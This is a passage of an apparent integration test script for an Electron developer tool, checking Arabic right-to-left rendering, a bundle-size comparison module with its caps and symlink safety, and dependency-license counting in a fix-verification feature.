    if (!label.startsWith('\u2066') || !label.endsWith('\u2069') || !/^(⌘|Ctrl\+)Enter$/.test(label.slice(1, -1))) throw new Error(`key('Enter') reads ${JSON.stringify(label)}`)
    return 'commit placeholder, Commit tooltip, change-row tooltip and "Open in editor" hint all use key(); no literal ⌘ in code'
  })

  await step('arabic builder: punctuation and signed figures land on the right side — measured in a real page', async () => {
    // Two things a string check cannot see, both found by laying the Arabic screen out in Chromium:
    //  1. The top bar / status bar / mode invite are laid out left-to-right. An Arabic label dropped in
    //     there draws its closing "…" or "." at the START of the sentence unless the label itself is
    //     marked right-to-left.
    //  2. The agent dock IS right-to-left, and there "+3 −1" and "+120 B" are drawn "3+ 1−" and
    //     "B 120+" unless the figure is pinned left-to-right.
    const ui = require(path.join(WORKDIR, 'arabic-ui', 'entry.js'))
    const { ar } = require(path.join(WORKDIR, 'rtl', 'i18n', 'locales', 'ar.js'))
    const h = ui.React.createElement
    const noop = () => {}
    const edit = { id: 'e1', path: 'src/app.js', isNew: false, added: 3, removed: 1, diff: [], confidence: 82, readBeforeWrite: true, sizeRatio: 0.1 }
    const receipt = { summary: 's', files: [{ path: 'a.ts', added: 4, removed: 2, bytesDelta: 120, verified: true }], checks: { ran: 1, passed: 1 }, tokens: { requests: 1, estTokens: 10, model: '' }, bytesDelta: 2048, durationMs: 65000, confidence: null, rollbackId: null, snapshot: null }
    const render = (lang) => {
      ui.setLocale(lang)
      try {
        return (
          ui.renderToStaticMarkup(h(ui.DiffPreview, { files: ui.deriveDiffFiles([edit], ui.translator(lang)), applied: [], blast: {}, config: {}, secrets: {}, onApply: noop, onReject: noop })) +
          ui.renderToStaticMarkup(h(ui.BuildReceiptCard, { receipt, onRollback: noop, rollingBack: false }))
        )
      } finally {
        ui.setLocale('en')
      }
    }
    const enDock = render('en')
    const arDock = render('ar')
    if (/class="(diff-stats|receipt-lines|receipt-bytes)"[^>]*dir=/.test(enDock) || / dir=/.test(enDock)) throw new Error('the English dock gained a direction attribute')

    const label = ar.topBar.openProject // ends in "…"
    const toast = ar.toasts.reverted // ends in "."
    if (!label.endsWith('…') || !toast.endsWith('.')) throw new Error('the probe strings no longer end in punctuation — pick two that do')
    const { BrowserWindow } = require('electron')
    app.on('window-all-closed', () => {})
    const page = path.join(WORKDIR, 'arabic-ui', 'bidi-probe.html')
    fs.writeFileSync(
      page,
      `<!doctype html><meta charset="utf-8"><body style="font:16px sans-serif;width:700px">` +
        `<p><button id="rawLabel">${label}</button></p><p><button id="fixLabel" dir="rtl">${label}</button></p>` +
        `<p><span id="rawToast">${toast}</span></p><p><span id="fixToast" dir="auto">${toast}</span></p>` +
        `<div dir="rtl"><p><span id="rawSign">+3</span></p><p><span id="rawBytes">+120 B</span></p>` +
        `<div id="dock">${arDock}</div></div>`
    )
    const win = new BrowserWindow({ show: false, width: 800, height: 900, webPreferences: { sandbox: true, contextIsolation: true } })
    try {
      await win.loadFile(page)
      const pos = await win.webContents.executeJavaScript(`(() => {
        const x = (node, i) => { const r = document.createRange(); r.setStart(node, i); r.setEnd(node, i + 1); return r.getBoundingClientRect().left }
        const ends = (el) => { const n = el.firstChild; return { first: x(n, 0), last: x(n, n.data.length - 1) } }
        const q = (sel) => document.querySelector(sel)
        return {
          rawLabel: ends(q('#rawLabel')), fixLabel: ends(q('#fixLabel')), rawToast: ends(q('#rawToast')), fixToast: ends(q('#fixToast')),
          rawSign: ends(q('#rawSign')), rawBytes: ends(q('#rawBytes')),
          add: ends(q('#dock .diff-stats .add')), del: ends(q('#dock .diff-stats .del')),
          rcAdd: ends(q('#dock .receipt-lines .add')), rcBytes: ends(q('#dock .receipt-bytes')),
          statBytes: ends([...document.querySelectorAll('#dock .receipt-stats span')].find((s) => /KB/.test(s.textContent)))
        }
      })()`)
      // The unprotected samples must reproduce the bug, or this check proves nothing.
      if (!(pos.rawLabel.last > pos.rawLabel.first) || !(pos.rawToast.last > pos.rawToast.first)) throw new Error('the unprotected Arabic label did not misplace its punctuation — the probe is not reproducing the bug')
      if (!(pos.rawSign.first > pos.rawSign.last) || !(pos.rawBytes.first > pos.rawBytes.last)) throw new Error('the unprotected "+3" did not flip in right-to-left text — the probe is not reproducing the bug')
      // Arabic reads right-to-left: the last character must be LEFT of the first.
      if (!(pos.fixLabel.last < pos.fixLabel.first)) throw new Error('an Arabic label marked right-to-left still draws its "…" at the start')
      if (!(pos.fixToast.last < pos.fixToast.first)) throw new Error('an Arabic toast with dir="auto" still draws its "." at the start')
      // Figures read left-to-right: the sign must be LEFT of the digits, the unit RIGHT of them.
      for (const id of ['add', 'del', 'rcAdd', 'rcBytes', 'statBytes']) {
        if (!(pos[id].first < pos[id].last)) throw new Error(`"${id}" is drawn backwards in the Arabic dock (first character at ${pos[id].first}, last at ${pos[id].last})`)
      }
    } finally {
      win.destroy()
    }

    // App.tsx cannot be rendered headlessly, so hold it to the fix in source: every translated label in
    // the top bar, the status bar and the mode invite carries the Arabic-only direction, and the toast
    // picks its own (most toasts are still English).
    const src = fs.readFileSync(path.join(SRC, 'renderer', 'src', 'App.tsx'), 'utf8')
    if (!/const sayDir = uiDir === 'rtl' \? \('rtl' as const\) : undefined/.test(src)) throw new Error('App.tsx lost sayDir, or it is no longer undefined in English')
    const tag = (needle) => {
      const i = src.indexOf(needle)
      if (i < 0) throw new Error(`App.tsx no longer has ${needle}`)
      const start = src.lastIndexOf('<', i)
      // up to the end of the opening tag (attributes may hold "=>" arrows, so stop at the first ">" that ends a line)
      return src.slice(start, src.indexOf('>\n', i) + 1)
    }
    for (const needle of [
      "tr('topBar.noProject')", 'onClick={openProject}', 'onClick={serverBusy ? stop : start}', 'onClick={undo}', 'className="mode-invite-text"',
      "tr('statusBar.preview.title')", "tr('statusBar.ai.title')", "tr('statusBar.agent.title')", "trf('statusBar.spend.titleRequests'", 'className="status-chip mode-chip"',
      "tr('statusBar.companyTitle')", "tr('statusBar.managedTitle')", 'status-chip air-gap-chip'
    ]) {
      if (!tag(needle).includes('dir={sayDir}')) throw new Error(`the element with ${needle} in App.tsx is not marked right-to-left for Arabic`)
    }
    if (!tag("'ok-box' : 'error-box'").includes("dir={sayDir ? 'auto' : undefined}")) throw new Error('the toast in App.tsx does not pick its own direction on the Arabic screen')

    // Wording: an idle agent is not "waiting" (that is the queue's word), and no Arabic label that
    // sits in a right-to-left chip starts a figure with "+" (it would be drawn "2+").
    if (ar.agent.health.idle === ar.agent.health.waiting.replace(/[:\s]*\{n\}/, '') || ar.agent.health.idle.includes('الانتظار')) throw new Error('the Arabic word for an idle agent is the queue\'s word for waiting')
    if (/\+\{/.test(ar.statusBar.agent.queued)) throw new Error('the Arabic queued note leads a number with "+", which right-to-left text draws after the number')
    return 'unprotected "…", "." and "+3" all land on the wrong side; labels (dir=rtl), toast (dir=auto), diff stats and receipt figures are drawn correctly; 13 App.tsx labels carry the direction'
  })

  // ---------- Build metrics: opt-in bundle size check (main/buildmetrics.ts) ----------
  await step('Bundle size (pure): delta lists added/removed/grew/shrank, ranks top by size, ignores source maps, plain-English headline', async () => {
    const bm = require(path.join(WORKDIR, 'main', 'buildmetrics.js'))
    const KB = 1024
    const before = { 'index.html': 1 * KB, 'js/app.js': 300 * KB, 'js/vendor.js': 90 * KB, 'old.css': 5 * KB, 'js/app.js.map': 900 * KB }
    const after = { 'index.html': 1 * KB, 'js/app.js': 310 * KB, 'js/vendor.js': 88 * KB, 'new.js': 6 * KB, 'js/app.js.map': 2000 * KB }
    const d = bm.bundleDelta(before, after)
    // 396 KB → 405 KB. The 1.1 MB of extra source map must NOT be in any of these numbers.
    if (d.totalBefore !== 396 * KB || d.totalAfter !== 405 * KB || d.delta !== 9 * KB) throw new Error('totals wrong (source maps leaked in?): ' + JSON.stringify([d.totalBefore, d.totalAfter, d.delta]))
    const names = (l) => l.map((c) => c.path).join(',')
    if (names(d.added) !== 'new.js' || names(d.removed) !== 'old.css' || names(d.grew) !== 'js/app.js' || names(d.shrank) !== 'js/vendor.js') {
      throw new Error('lists wrong: ' + JSON.stringify({ a: names(d.added), r: names(d.removed), g: names(d.grew), s: names(d.shrank) }))
    }
    if (d.grew[0].delta !== 10 * KB || d.shrank[0].delta !== -2 * KB || d.removed[0].delta !== -5 * KB || d.added[0].after !== 6 * KB) throw new Error('per-file deltas wrong')
    // top = biggest absolute change first, across all four kinds, capped at N.
    if (names(d.top) !== 'js/app.js,new.js,old.css,js/vendor.js') throw new Error('top order wrong: ' + names(d.top))
    if (bm.bundleDelta(before, after, 2).top.length !== 2) throw new Error('top N cap ignored')
    if (d.headline !== 'Your app got 9 KB bigger (2%)') throw new Error('headline wrong: ' + d.headline)
    if (bm.bundleHeadline(400 * KB, 388 * KB) !== 'Your app got 12 KB smaller (3%)') throw new Error('smaller headline wrong: ' + bm.bundleHeadline(400 * KB, 388 * KB))
    // Identical → "No size change" and four empty lists (a map-only difference is not a change).
    const same = bm.bundleDelta(before, { ...before, 'js/app.js.map': 1 })
    if (same.headline !== 'No size change' || same.delta !== 0 || same.top.length) throw new Error('identical snapshots should be no change: ' + JSON.stringify(same))
    // Nothing before → no percentage is invented; a tiny change never rounds to "0%".
    if (/%/.test(bm.bundleHeadline(0, 5 * KB))) throw new Error('a percent of nothing was invented: ' + bm.bundleHeadline(0, 5 * KB))
    if (bm.bundleDelta({}, { 'a.js': 10 }).percent !== null) throw new Error('percent should be null with no baseline')
    if (bm.bundleHeadline(1000 * KB, 1000 * KB + 100) !== 'Your app got 100 bytes bigger (less than 1%)') throw new Error('tiny change headline: ' + bm.bundleHeadline(1000 * KB, 1000 * KB + 100))
    // Hashed names: the same file under a new content hash is "grew", not removed+added.
    const h = bm.bundleDelta({ 'assets/index-3f9a2c1b.js': 100, 'assets/main.81bbd0e2.css': 50 }, { 'assets/index-77aa01ff.js': 160, 'assets/main.c0ffee12.css': 50 })
    if (h.added.length || h.removed.length || names(h.grew) !== 'assets/index-77aa01ff.js' || h.grew[0].before !== 100) throw new Error('hashed rename not paired: ' + JSON.stringify(h))
    // …but an ordinary word is not a hash, and colliding stripped names fall back to exact paths.
    if (bm.stableName('js/my-component.js') !== 'js/my-component.js') throw new Error('a plain word was treated as a hash')
    const c = bm.bundleDelta({ 'c/chunk-aaaa1111.js': 10, 'c/chunk-bbbb2222.js': 20 }, { 'c/chunk-aaaa1111.js': 10, 'c/chunk-bbbb2222.js': 25 })
    if (names(c.grew) !== 'c/chunk-bbbb2222.js' || c.added.length || c.removed.length) throw new Error('colliding hashed names mis-paired: ' + JSON.stringify(c))
    if (bm.formatBytes(1536) !== '1.5 KB' || bm.formatBytes(1) !== '1 byte' || bm.formatBytes(5 * KB * KB) !== '5 MB') throw new Error('formatBytes wrong')
    return 'totals exclude maps; four lists + top-N ranked; bigger/smaller/no-change headlines; hashed renames paired'
  })

  await step('Bundle size (disk): finds the build folder, never builds, compares with the last different check, flags stale output, survives a corrupt store', async () => {
    const bm = require(path.join(WORKDIR, 'main', 'buildmetrics.js'))
    const bp = path.join(WORKDIR, 'bundleproj')
    fs.mkdirSync(path.join(bp, 'src'), { recursive: true })
    fs.writeFileSync(path.join(bp, 'package.json'), '{"name":"b","scripts":{"build":"node -e \\"require(\'fs\').writeFileSync(\'BUILD_RAN\',\'1\')\\""}}')
    fs.writeFileSync(path.join(bp, 'src/app.js'), 'console.log(1)\n')
    const t = (file, secondsAgo) => { const d = new Date(Date.now() - secondsAgo * 1000); fs.utimesSync(file, d, d) }
    t(path.join(bp, 'src/app.js'), 600)

    // No output folder at all → the exact error the UI keys on, and nothing gets built to make one.
    const none = bm.measureBundle(bp)
    if (none.error !== 'no build output yet' || none.snapshot !== null || none.delta !== null) throw new Error('no-output case wrong: ' + JSON.stringify(none))
    if (fs.existsSync(path.join(bp, 'BUILD_RAN')) || fs.existsSync(path.join(bp, 'dist'))) throw new Error('the size check ran the build')
    // An EMPTY candidate folder is not a build either.
    fs.mkdirSync(path.join(bp, 'dist'))
    if (bm.measureBundle(bp).error !== 'no build output yet') throw new Error('an empty dist was treated as a build')
    if ('error' in bm.measureBuildOutput('relative/path') === false) throw new Error('a relative root was accepted')

    fs.mkdirSync(path.join(bp, 'dist/assets'), { recursive: true })
    fs.writeFileSync(path.join(bp, 'dist/index.html'), 'x'.repeat(100))
    fs.writeFileSync(path.join(bp, 'dist/assets/app.js'), 'x'.repeat(2000))
    fs.writeFileSync(path.join(bp, 'dist/assets/app.js.map'), 'x'.repeat(9000))
    // A node_modules edit must not count as a source change.
    fs.mkdirSync(path.join(bp, 'node_modules/x'), { recursive: true })
    fs.writeFileSync(path.join(bp, 'node_modules/x/index.js'), '1')

    const first = bm.measureBundle(bp)
    const s = first.snapshot
    if (!s || s.outputDir !== 'dist') throw new Error('dist not found: ' + JSON.stringify(first))
    if (s.total !== 2100 || s.fileCount !== 2 || s.sourceMapBytes !== 9000 || s.sourceMapCount !== 1) throw new Error('snapshot totals wrong: ' + JSON.stringify([s.total, s.fileCount, s.sourceMapBytes, s.sourceMapCount]))
    if (s.files['assets/app.js'] !== 2000) throw new Error('paths should be relative with forward slashes: ' + Object.keys(s.files))
    if (first.delta !== null || first.previousAt !== null) throw new Error('first check must have nothing to compare with')
    if (s.stale || s.staleNote) throw new Error('fresh build reported as out of date (node_modules counted as source?)')
    if (s.truncated || first.partial) throw new Error('small build reported as truncated')

    // Checking again WITHOUT a rebuild must not invent a comparison or lose the next one.
    await sleep(15) // a later clock tick, so "which check was it compared with" is actually tested
    const again = bm.measureBundle(bp)
    if (again.delta !== null) throw new Error('identical re-check produced a delta: ' + JSON.stringify(again.delta))
    if (again.snapshot.capturedAt === first.snapshot.capturedAt) throw new Error('fixture: the re-check must happen at a later time')

    // "Rebuild": the app grows by 500 bytes and gains a file.
    fs.writeFileSync(path.join(bp, 'dist/assets/app.js'), 'x'.repeat(2500))
    fs.writeFileSync(path.join(bp, 'dist/assets/extra.css'), 'x'.repeat(300))
    const second = bm.measureBundle(bp)
    if (!second.delta || second.delta.delta !== 800 || second.delta.totalBefore !== 2100 || second.delta.totalAfter !== 2900) throw new Error('delta vs previous wrong: ' + JSON.stringify(second.delta))
    if (second.delta.grew[0].path !== 'assets/app.js' || second.delta.added[0].path !== 'assets/extra.css') throw new Error('changed files wrong')
    if (second.delta.headline !== 'Your app got 800 bytes bigger (38%)') throw new Error('headline: ' + second.delta.headline)
    if (second.previousAt !== first.snapshot.capturedAt) throw new Error('previousAt should be the first check')
    // Pressing the button twice keeps comparing against the build BEFORE this one.
    const third = bm.measureBundle(bp)
    if (!third.delta || third.delta.delta !== 800) throw new Error('re-check erased the comparison: ' + JSON.stringify(third.delta))

    // Source edited after the build → says so, in the agreed words.
    t(path.join(bp, 'dist/index.html'), 300); t(path.join(bp, 'dist/assets/app.js'), 300); t(path.join(bp, 'dist/assets/extra.css'), 300); t(path.join(bp, 'dist/assets/app.js.map'), 300)
    fs.writeFileSync(path.join(bp, 'src/app.js'), 'console.log(2)\n')
    const stale = bm.measureBuildOutput(bp)
    if (!stale.stale || !/out of date/.test(stale.staleNote || '') || !/run your build first/.test(stale.staleNote || '')) throw new Error('stale build not flagged: ' + JSON.stringify([stale.stale, stale.staleNote]))
    // A non-code file (notes) newer than the build is not a reason to call it stale.
    t(path.join(bp, 'src/app.js'), 600)
    fs.writeFileSync(path.join(bp, 'NOTES.md'), 'hi')
    if (bm.measureBuildOutput(bp).stale) throw new Error('a notes file made the build look out of date')

    // The caps are real: a folder nested past the depth cap → truncated, and the measure is marked partial.
    if (!(bm.MAX_OUTPUT_FILES > 0 && bm.MAX_OUTPUT_DEPTH > 0)) throw new Error('caps missing')
    let deep = path.join(bp, 'dist')
    for (let i = 0; i < bm.MAX_OUTPUT_DEPTH + 2; i++) deep = path.join(deep, 'd')
    fs.mkdirSync(deep, { recursive: true })
    fs.writeFileSync(path.join(deep, 'too-deep.js'), 'x'.repeat(77))
    const capped = bm.measureBundle(bp)
    if (!capped.snapshot.truncated || !capped.partial) throw new Error('depth cap not reported')
    if (Object.keys(capped.snapshot.files).some((f) => f.endsWith('too-deep.js'))) throw new Error('walked past the depth cap')
    // A symlink out of the project is never followed.
    try {
      fs.symlinkSync(os.homedir(), path.join(bp, 'dist/escape'))
      if (Object.keys(bm.measureBuildOutput(bp).files).some((f) => f.startsWith('escape'))) throw new Error('followed a symlink out of the build folder')
    } catch (e) { if (/followed a symlink/.test(e.message)) throw e /* symlinks unsupported here — skip */ }

    // The store lives under userData and a corrupt/old-shape file is ignored, never thrown on.
    const storeDir = path.join(app.getPath('userData'), 'bundle-size')
    const stored = fs.readdirSync(storeDir).map((f) => path.join(storeDir, f))
    if (stored.length !== 1) throw new Error('expected exactly one per-project store file, got ' + stored.length)
    for (const bad of ['{ not json', '{"current":{"capturedAt":1,"outputDir":"dist","total":5,"files":{"a.js":"big"}}}', '{"current":{"files":[]}}', 'null']) {
      fs.writeFileSync(stored[0], bad)
      const r = bm.measureBundle(bp) // must not throw
      if (r.delta !== null || !r.snapshot) throw new Error('a corrupt store produced a comparison: ' + bad)
    }
    if (bm.validSnapshot({ capturedAt: 1, outputDir: 'dist', total: 1, files: { 'a.js': -1 } })) throw new Error('negative size accepted')

    // A different output folder is a different thing: never diff "build" against ".next/static".
    const other = path.join(WORKDIR, 'bundleproj2')
    fs.mkdirSync(path.join(other, 'build'), { recursive: true })
    fs.mkdirSync(path.join(other, '.next/static'), { recursive: true })
    fs.writeFileSync(path.join(other, 'build/a.js'), 'x'.repeat(10))
    fs.writeFileSync(path.join(other, '.next/static/b.js'), 'x'.repeat(40))
    fs.writeFileSync(path.join(other, '.next/BUILD_ID'), 'fixture') // a finished Next build, not a dev preview
    if (bm.measureBundle(other).snapshot.outputDir !== 'build') throw new Error('candidate order wrong')
    fs.rmSync(path.join(other, 'build'), { recursive: true })
    const moved = bm.measureBundle(other)
    if (moved.snapshot.outputDir !== '.next/static' || moved.delta !== null) throw new Error('compared across two different output folders: ' + JSON.stringify(moved.delta))

    // The channel is wired end to end: name, preload bridge, main handler, typed API, and the card.
    const { IPC } = require(path.join(WORKDIR, 'shared', 'ipc.js'))
    if (IPC.measureBundle !== 'studio:measure-bundle') throw new Error('IPC channel missing')
    const read = (rel) => fs.readFileSync(path.join(SRC, rel), 'utf8')
    if (!/measureBundle:\s*invoke\(IPC\.measureBundle\)/.test(read('preload/index.ts'))) throw new Error('preload does not expose measureBundle')
    if (!/ipcMain\.handle\(IPC\.measureBundle,[^\n]*measureBundle\(root\)/.test(read('main/index.ts'))) throw new Error('main does not handle measureBundle')
    if (!/measureBundle:\s*\(root: string\)\s*=>\s*Promise<BundleMeasure>/.test(read('shared/types.ts'))) throw new Error('StudioApi.measureBundle missing')
    const card = read('renderer/src/components/insight/BundleSizeCard.tsx')
    if (!/window\.studio\.measureBundle\(/.test(card) || !/Check app size/.test(card)) throw new Error('the card does not call the channel')
    // Opt-in means opt-in: the only call is inside the click handler — no effect measures on mount.
    if ((card.match(/measureBundle\(/g) || []).length !== 1 || !/onClick=\{\(\) => void run\(\)\}/.test(card)) throw new Error('the size check must run only from the button')
    if (!/<BundleSizeCard /.test(read('renderer/src/components/insight/insight-review.tsx'))) throw new Error('the card is not mounted in Insight')
    return 'none→"no build output yet" (no build run); dist measured, maps separate; idempotent re-check; +800 bytes delta; stale flagged; caps + symlink + corrupt store safe; wired'
  })

  await step('Bundle size (review fixes): an unchanged file is never "removed + added", icon folders and dev previews are not measured as the app, malformed sizes are ignored, file cap is real', async () => {
    const bm = require(path.join(WORKDIR, 'main', 'buildmetrics.js'))
    const names = (l) => l.map((c) => c.kind + ':' + c.path).join(',')
    // A new hashed chunk beside an UNCHANGED hashed chunk: only the new one is reported.
    const d1 = bm.bundleDelta({ 'c/chunk-aaaa1111.js': 10 }, { 'c/chunk-aaaa1111.js': 10, 'c/chunk-cccc3333.js': 5 })
    if (names(d1.top) !== 'added:c/chunk-cccc3333.js' || d1.removed.length) throw new Error('unchanged file reported as changed: ' + names(d1.top))
    // Same shape with names that merely look hashed (image sizes).
    const d2 = bm.bundleDelta({ 'image-1920x1080.jpg': 10 }, { 'image-1920x1080.jpg': 10, 'image-1280x720.jpg': 5 })
    if (names(d2.top) !== 'added:image-1280x720.jpg') throw new Error('look-alike names mis-paired: ' + names(d2.top))
    // Two leftovers on one side that could both be "the" renamed file → no guess, plain added/removed.
    const d3 = bm.bundleDelta({ 'a/app-aaaa1111.js': 10 }, { 'a/app-bbbb2222.js': 10, 'a/app-cccc3333.js': 12 })
    if (d3.grew.length || d3.shrank.length || d3.added.length !== 2 || d3.removed.length !== 1) throw new Error('ambiguous rename was guessed: ' + JSON.stringify(d3))
    // Malformed input never throws and never produces negative or NaN sizes.
    const d4 = bm.bundleDelta(null, { 'a.js': 'big', 'b.js': -5, 'c.js': NaN, 'd.js': 3 })
    if (d4.totalAfter !== 3 || d4.delta !== 3 || d4.added.some((c) => c.after < 0 || !Number.isFinite(c.after))) throw new Error('malformed sizes leaked: ' + JSON.stringify(d4))
    if (bm.bundleDelta([1, 2], 'str').headline !== 'No size change') throw new Error('a non-object snapshot was diffed')
    if (bm.bundleHeadline(NaN, 5) !== 'Your app got 5 bytes bigger') throw new Error('NaN total: ' + bm.bundleHeadline(NaN, 5))
    if (bm.formatBytes(1024 * 1024 - 1) !== '1 MB') throw new Error('unit roll-over: ' + bm.formatBytes(1024 * 1024 - 1))

    const mk = (p, c) => { fs.mkdirSync(path.dirname(p), { recursive: true }); fs.writeFileSync(p, c) }
    // A desktop app keeps icons in "build" and its real output in "out": measure "out".
    const el = path.join(WORKDIR, 'bundle-el')
    mk(path.join(el, 'build/icon.png'), 'x'.repeat(500))
    mk(path.join(el, 'out/main/index.js'), 'x'.repeat(3000))
    const e = bm.measureBuildOutput(el)
    if (e.outputDir !== 'out' || e.total !== 3000) throw new Error('icon folder measured as the app: ' + JSON.stringify([e.outputDir, e.total]))
    // …but a folder with no web files is still measured when it is all there is.
    fs.rmSync(path.join(el, 'out'), { recursive: true })
    if (bm.measureBuildOutput(el).outputDir !== 'build') throw new Error('non-web fallback lost')
    // A Next.js development preview (no BUILD_ID) is not a build; a finished build is.
    const nx = path.join(WORKDIR, 'bundle-nx')
    mk(path.join(nx, '.next/static/chunks/main.js'), 'x'.repeat(9000))
    if (bm.measureBuildOutput(nx).error !== 'no build output yet') throw new Error('a development preview was measured as the app')
    mk(path.join(nx, '.next/BUILD_ID'), 'abc')
    const n = bm.measureBuildOutput(nx)
    if (n.outputDir !== '.next/static' || n.total !== 9000) throw new Error('finished Next build not measured: ' + JSON.stringify(n))
    // The file-count cap: one file over → truncated + partial, and exactly the cap is counted.
    const fc = path.join(WORKDIR, 'bundle-fc')
    fs.mkdirSync(path.join(fc, 'dist'), { recursive: true })
    for (let i = 0; i <= bm.MAX_OUTPUT_FILES; i++) fs.writeFileSync(path.join(fc, 'dist', 'f' + i + '.js'), 'x')
    const c = bm.measureBundle(fc)
    if (!c.snapshot.truncated || !c.partial || c.snapshot.fileCount !== bm.MAX_OUTPUT_FILES) throw new Error('file cap not enforced: ' + JSON.stringify([c.snapshot.fileCount, c.snapshot.truncated, c.partial]))
    // The "nothing found" wording does not claim the project was never built.
    const card = fs.readFileSync(path.join(SRC, 'renderer/src/components/insight/BundleSizeCard.tsx'), 'utf8')
    if (/has not been built yet/.test(card) || !/No finished build was found in the usual places/.test(reviewWording())) throw new Error('card overclaims that the project was never built')
    return 'exact-path match first, unambiguous hash pairing only; out over build icons; dev .next skipped; bad sizes → 0; 5000-file cap'
  })

  // ---------- wave-22 leftovers ----------
  await step('wave-22 leftovers: Fix-Verify never counts license notes as dependency problems, except for the license item itself (one shared helper on both sides)', async () => {
    const ap = require(path.join(WORKDIR, 'shared', 'actionplan.js'))
    const { buildActionPlan, kindProblemCount, depsProblemCount, isLicenseItem, verifyFix } = ap
    if (typeof depsProblemCount !== 'function' || typeof isLicenseItem !== 'function') throw new Error('the shared deps-count helper is missing')
    const f = (kind, severity = 'low') => ({ severity, kind, package: 'p-' + kind, message: 'm' })
    const rep = (findings) => ({ ok: false, verdict: '', depCount: 5, hasLockfile: true, findings })
    // A tidy item with two unused packages and one license note: the note is not tidy work.
    const beforeRep = rep([f('unused'), f('heavyweight'), f('license-copyleft', 'medium')])
    const tidy = buildActionPlan({ dependency: beforeRep }).items.find((i) => i.kind === 'deps')
    if (!tidy || !/tidy/i.test(tidy.title) || isLicenseItem(tidy)) throw new Error('fixture: expected the tidy item, got ' + JSON.stringify(tidy))
    const before = kindProblemCount('deps', { dependency: beforeRep }, tidy)
    if (before !== 2) throw new Error('a license note was counted as a dependency problem (before should be 2): ' + before)
    if (kindProblemCount('deps', { dependency: beforeRep }) !== 2) throw new Error('without an item the count must still leave the license note out')
    // The fix removes both unused packages; the license note is still there. That is "Fixed".
    const afterRep = rep([f('license-copyleft', 'medium')])
    const after = depsProblemCount(afterRep, isLicenseItem(tidy))
    const v = verifyFix('deps', before, after)
    if (after !== 0 || v.status !== 'fixed' || !/^Fixed — 2 package problems → 0\.$/.test(v.headline)) throw new Error('a successful tidy fix that leaves a license note must read "Fixed": ' + JSON.stringify(v))
    // A half-done tidy fix is still only "Better".
    if (verifyFix('deps', before, depsProblemCount(rep([f('unused'), f('license-missing')]), false)).status !== 'improved') throw new Error('one of two problems left must read "Better"')
    // The license item: license notes ARE what is counted — and only they are.
    const licRep = rep([f('license-copyleft', 'medium'), f('license-missing')])
    const lic = buildActionPlan({ dependency: licRep }).items.find((i) => i.kind === 'deps')
    if (!lic || !isLicenseItem(lic)) throw new Error('fixture: expected the license item, got ' + JSON.stringify(lic))
    if (kindProblemCount('deps', { dependency: licRep }, lic) !== 2 || kindProblemCount('deps', { dependency: licRep }) !== 2) throw new Error('the license item must count its license notes')
    if (verifyFix('deps', 2, depsProblemCount(rep([f('license-missing')]), true)).status !== 'improved') throw new Error('one license note left must read "Better"')
    if (verifyFix('deps', 2, depsProblemCount(rep([f('unused')]), true)).status !== 'fixed') throw new Error('for the license item a non-license finding must not keep it open')
    if (depsProblemCount(null) !== 0 || depsProblemCount(undefined, true) !== 0) throw new Error('an audit that never ran must count 0')
    if (isLicenseItem({ kind: 'security', title: 'Check package licenses' })) throw new Error('only a deps item can be the license item')
    // Both sides go through the helper: App takes the after-count from depsProblemCount with the SAME
    // "is this the license item" answer it stored when the fix was started.
    const appSrc = fs.readFileSync(path.join(SRC, 'renderer/src/App.tsx'), 'utf8')
    if (!/after = depsProblemCount\(await window\.studio\.dependencyAudit\(project\.path\), pendingVerify\.licenseItem\)/.test(appSrc)) throw new Error('App does not take the deps after-count from the shared helper')
    if (/dependencyAudit\(project\.path\)\)\.findings\.length/.test(appSrc)) throw new Error('App still counts every dependency finding (license notes included) after a fix')
    if (!/before: kindProblemCount\(item\.kind, signals, item\), licenseItem: isLicenseItem\(item\)/.test(appSrc)) throw new Error('App does not record which item the fix was started from')
    return 'tidy 2+1 license → before 2, after 0 = Fixed; license item counts only license notes; App uses the helper on the after side'
  })

  await step('wave-22 leftovers: Dependencies says whether licenses were checked, Run Doctor tags a guessed step "best guess" (rendered for real)', async () => {
    execSync(
      `"${esbuild}" "${path.join(SRC, 'renderer', 'src', 'components', 'insight', 'review-blocks.tsx')}" ` +
        `--outdir="${path.join(WORKDIR, 'insightblocks')}" --bundle --external:react --external:react-dom --format=cjs --platform=node --jsx=transform --log-level=silent`,
      { cwd: REPO }
    )
    const React = require('react')
    const { renderToStaticMarkup } = require('react-dom/server')
    const blocks = require(path.join(WORKDIR, 'insightblocks', 'review-blocks.js'))
    const dep = (licensesChecked) => ({ ok: true, verdict: 'Looks consistent.', depCount: 13, hasLockfile: true, findings: [], ...(licensesChecked === undefined ? {} : { licensesChecked }) })
    const html = (report) => renderToStaticMarkup(React.createElement(blocks.DependencyFindings, { report }))
    if (!html(dep(13)).includes('Licenses checked: 13 packages')) throw new Error('checked count not shown: ' + html(dep(13)))
    if (!html(dep(1)).includes('Licenses checked: 1 package<')) throw new Error('singular wrong: ' + html(dep(1)))
    {
      const h = html(dep(null))
      if (!h.includes('Licenses not checked (packages not installed yet)') || /Licenses checked:/.test(h)) throw new Error('an unchecked project must say licenses were NOT checked: ' + h)
    }
    // (review) A project with NO package.json gets a report without the field at all. It has no packages
    // to install, so the line must not claim "packages not installed yet" — the REAL audit proves the shape.
    {
      const { dependencyAudit } = require(path.join(WORKDIR, 'main', 'dependency.js'))
      const bare = path.join(WORKDIR, 'lic-nopkg')
      fs.mkdirSync(bare, { recursive: true })
      fs.writeFileSync(path.join(bare, 'main.py'), 'print(1)\n')
      const real = dependencyAudit(bare)
      if (real.licensesChecked !== undefined) throw new Error('fixture: a project with no package.json should carry no licensesChecked: ' + JSON.stringify(real))
      const h = html(real)
      if (!h.includes('>Licenses not checked.<') || /not installed|Licenses checked:/.test(h)) throw new Error('no package.json must not read as "packages not installed yet": ' + h)
      // …while a real package.json with nothing installed does give the reason.
      const uninstalled = path.join(WORKDIR, 'lic-uninstalled')
      fs.mkdirSync(uninstalled, { recursive: true })
      fs.writeFileSync(path.join(uninstalled, 'package.json'), JSON.stringify({ name: 'x', dependencies: { leftpad: '1.0.0' } }))
      if (!html(dependencyAudit(uninstalled)).includes('Licenses not checked (packages not installed yet)')) throw new Error('packages not installed must say so: ' + html(dependencyAudit(uninstalled)))
    }
    if (blocks.licensesCheckedLine({ licensesChecked: NaN }) !== 'Licenses not checked (packages not installed yet)') throw new Error('a non-number must read as not checked')
    if (!html(dep(0)).includes('Licenses checked: 0 packages')) throw new Error('zero read is still a statement of what was read')
    // Run Doctor: the REAL fold's guessed Python start carries the tag; a known command does not.
    const { buildRunbook } = require(path.join(WORKDIR, 'shared', 'runbook.js'))
